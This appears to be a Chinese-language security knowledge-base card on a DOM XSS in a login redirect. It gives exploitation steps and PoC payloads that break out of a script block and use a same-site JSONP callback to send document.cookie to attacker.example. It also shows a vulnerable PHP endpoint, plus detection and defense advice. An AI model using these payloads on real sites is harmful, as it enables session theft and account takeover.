---
id: web-generic-xss-location-href-script-breakout-jsonp-callback-cookie
title: JS 跳转 location.href 拼接可控 URL 的 DOM XSS：用 </script><script src=同源 JSONP?callback=...> 逃出 script 块，执行任意 JS 读取 document.cookie 外带
type: scenario
domain: web
path: web/generic/xss
technique: location-href-script-breakout-jsonp-callback-cookie-exfil
tags:
- xss
- dom-xss
- location-href
- script-breakout
- jsonp
- callback
- cookie
- js-redirect
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:47:38+08:00'
  notes: 已对照原文核对：login.php 对 n_url 仅 trim 后 echo <script nonce=...>window.location.href='<n_url>?token=<usertoken>'</script>；payload </script><script src="同站 getmessage.php?callback=window.location.href='http://xxx?cookie='+document.cookie;//"></script>；JS 顺序执行新建 script 块隔离前一错误块；存储型变体为 username 无过滤 + btoa(document.cookie) 前缀，均与原文一致。占位域名已匿名化。dedup 与 document.write/JSONP 等卡区分成立；n_url 的 token 外带（open redirect）部分已由既有卡覆盖并在 skipped 说明。
url: /docs/web/generic/xss/web-generic-xss-location-href-script-breakout-jsonp-callback-cookie/
draft: false
kb_aliases:
- location.href DOM XSS
- 跳转参数 DOM XSS
- 闭合 script 标签逃逸 JS 跳转
- script src jsonp callback 读 cookie
- JS 跳转 引发的 DOM XSS
- 同源 JSONP 执行任意 JS
---

## 一句话结论

当登录/跳转页把用户可控 URL 不转义地拼进内联脚本 `<script>window.location.href='<输入>?token=<用户令牌>'</script>` 时，输入 `</script><script src="<同站 JSONP 端点>?callback=window.location.href='http://<攻击者>/?cookie='+document.cookie;//"></script>` 即可提前结束当前 script 块并新起一个脚本块：HTML 解析器在 JS 字符串内遇到 `</script>` 也会关闭脚本，新块借站内 JSONP 回调在目标源执行任意 JS，读出 `document.cookie` 并跳转外带到攻击者日志。

## 原理

- **服务端直接拼接**：登录页处理跳转参数（如 `n_url`）时只做 `trim`，随即 `echo "<script nonce='...'>window.location.href='".$n_url."?token=".$usertoken."'</script>"`——用户输入落在 `<script>` 内的 JS 字符串里，没有 HTML/JS 转义，也没有目标域名白名单。
- **JS 跳转值得怀疑**：跳转有两种，服务端 `Location` 头（302）与 JS `location.href` 赋值。后者说明用户输入进了 script 上下文，可以考虑 DOM XSS；只要 URL 出现在脚本里，就存在闭合标签逃逸的可能。
- **`</script>` 优先级高于 JS 字符串**：HTML 解析器在 `<script>` 元素内只按 `</script>` 结束元素，不理解 JS 引号转义——即使它处在单引号字符串内。因此输入 `</script>` 就结束了当前 script 块，后面的 `<script src=...>` 成为新的可执行块；`>` 放在最前面是为了把残留的引号/标签残片包成无害文本。
- **为什么要新建 script 块**：JS 顺序执行，同一 script 块里只要前面的语句因注入而语法错误/抛异常，后续语句就都不会执行。拆成新 `<script>` 块后，前一个块的错误不会影响新块（这也是把 `location.href='` 后面残留的 `?token=...'</script>` 变成无害文本、由新块接管执行的关键）。
- **用同站 JSONP 当 JS 执行器**：目标站没有通用执行点，但站内存在 `getmessage.php?callback=<任意 JS>` 之类把 callback 原样拼进脚本返回的 JSONP 端点；把它放进新 `<script src>`，callback 里的 `window.location.href='http://attacker/?cookie='+document.cookie;//` 就在目标源下执行，`//` 注释掉端点附加的 `(...)` 残片。
- **能读到什么**：`document.cookie` 包含当前页面可读的所有 cookie，包括 Domain 设为父域（如 `.example.com`）而在子域（如 `auth.example.com`）下也能读到的 cookie。
- **存储型变体**：若用户可控文本（如用户名）在页面里没有任何过滤就输出，可注册 `<script src=//auth.<target>/getmessage.php?callback=location='http://attacker/'+btoa(document.cookie);//></script>` 当前缀，访问带有效 token 的 URL 时触发（`btoa` 编码 cookie，也能规避部分长度限制）。

## 触发条件

- 页面把用户可控输入拼进 `<script>` 内的 JS 字符串（典型：`location.href='<url>'` 跳转），`<`/`>`/引号未做转义。
- 目标站存在同源、callback 可控且原样输出的 JSONP 端点可作 JS 执行器（或页面已有其它可执行任意 JS 的 gadget）。
- 受害者（管理员/bot）会访问攻击者构造的完整 URL，其页面上下文携带目标 cookie（含父域 cookie）。
- 页面无严格 CSP 阻断注入的 `<script src>`（若存在 CSP，注入的脚本需同源且被 `script-src 'self'` 放行）。

## 利用步骤

1. 找到 JS 跳转点：响应 HTML 中出现 `location.href='<可控参数>...'`；用 `'`、`</script>`、`<script>` 探测转义与过滤。
2. 在站内找 JSONP 执行器：搜索回显 `callback` 的端点（消息、分享、用户信息等接口），确认 callback 原样输出。
3. 构造 payload：`</script><script src="//auth.<target>/<jsonp>?callback=window.location.href='http://<attacker>/?cookie='+document.cookie;//"></script>`，对 `n_url` 整体做 URL 编码。
4. 把完整 URL 发给受害者（或 bot）；token 会被拼在参数后，页面加载后新 script 块执行 JSONP 回调，cookie 被带进攻击者访问日志。
5. 若存在无过滤的存储型输出点（如用户名），改用 `<script src=//auth.<target>/<jsonp>?callback=location='http://attacker/'+btoa(document.cookie);//></script>`，再让受害者访问带有效 token 的入口。

## PoC

注入片段（原页面为 `<script nonce='...'>window.location.href='<n_url>?token=<用户令牌>'</script>`）：

```html
</script><script src="http://auth.target.example/getmessage.php?callback=window.location.href='http://attacker.example/?cookie='+document.cookie;//"></script>
```

URL 编码后的入口：

```text
http://auth.target.example/login.php?n_url=%3E%3C%2fscript%3E%3Cscript%20src%3D%22http%3A%2f%2fauth.target.example%2fgetmessage.php%3Fcallback%3Dwindow.location.href%3D%27http%3A%2f%2fattacker.example%2F%3Fcookie%3D%27%252bdocument.cookie%3B%2f%2f%22%3E%3C%2fscript%3E
```

存储型用户名变体：

```html
<script src=//auth.target.example/getmessage.php?callback=location='http://attacker.example/'+btoa(document.cookie);//></script>
```

JSONP 端点形态（callback 原样输出）：

```php
<?php
$cb = $_GET['callback'];                // 未做白名单/转义
echo "<script>" . $cb . "();</script>"; // callback 被当作 JS 代码原样拼入，尾部的 (); 可被 // 注释
```

## 变体与关联

- **同模式案例**：把搜索词直接 echo 进 `location.href` 后闭合 `</script>` 的反射型 XSS 见 `web-generic-xss-zzcms-inc-top-search-lb-location-href-reflection`；查询参数流入 `location.href`/`form.action` 未校验 scheme 可用 `javascript:` 伪协议执行见 `web-generic-xss-dom-js-scheme-navigation-sink`、`web-generic-xss-hidden-input-value-window-open-javascript-uri`。
- **JSONP 作为执行器**：`web-generic-xss-document-write-script-src-param-jsonp`、`web-generic-xss-some-jsonp-callback-window-opener-method-execution`、`web-generic-xss-some-jsonp-callback-document-write-staging`。
- **同页另一半**：同一跳转参数 `n_url` 还会把 token 拼到 `n_url?token=...` 并跳转到攻击者域名，造成令牌泄露/账号接管，与 `web-generic-open-redirect-login-redirect-param-jwt-token-leak-ato` 同类。
- **边界**：对 `<`/`>` 做 HTML 转义、用 `<` JSON 编码输出到脚本、或严格 CSP（不让注入源/不用 `'self'`）时失效；JS 上下文里若被放进 `JSON.parse('...')` 等位置需另行构造。

## 检测与防御

- **输出到脚本上下文**：不要用字符串拼接把输入写进 `<script>`；必须传数据时用 `json_encode` 并确保 `<` 被转义为 `<`（防止 `</script>` 提前闭合）；跳转目标用域名白名单校验，或改由服务端 302 + 校验后的相对路径完成。
- **CSP**：`script-src 'nonce-...'`（不给 `'self'` 留可用 JSONP 端点）或对 callback 端点做白名单/转义，避免站内 JSONP 被当执行器。
- **存储侧**：用户名等用户可控字段输出前必须 HTML 转义。
- **检测**：请求参数里出现 `</script`、`%3c%2fscript`、`<script`、`callback=`、`document.cookie`、`window.location.href`；登录页响应中 `location.href=` 后紧跟可疑输入；JSONP 端点收到含 JS 代码的 callback；监控 `document.cookie` 经跳转外带的出站请求。
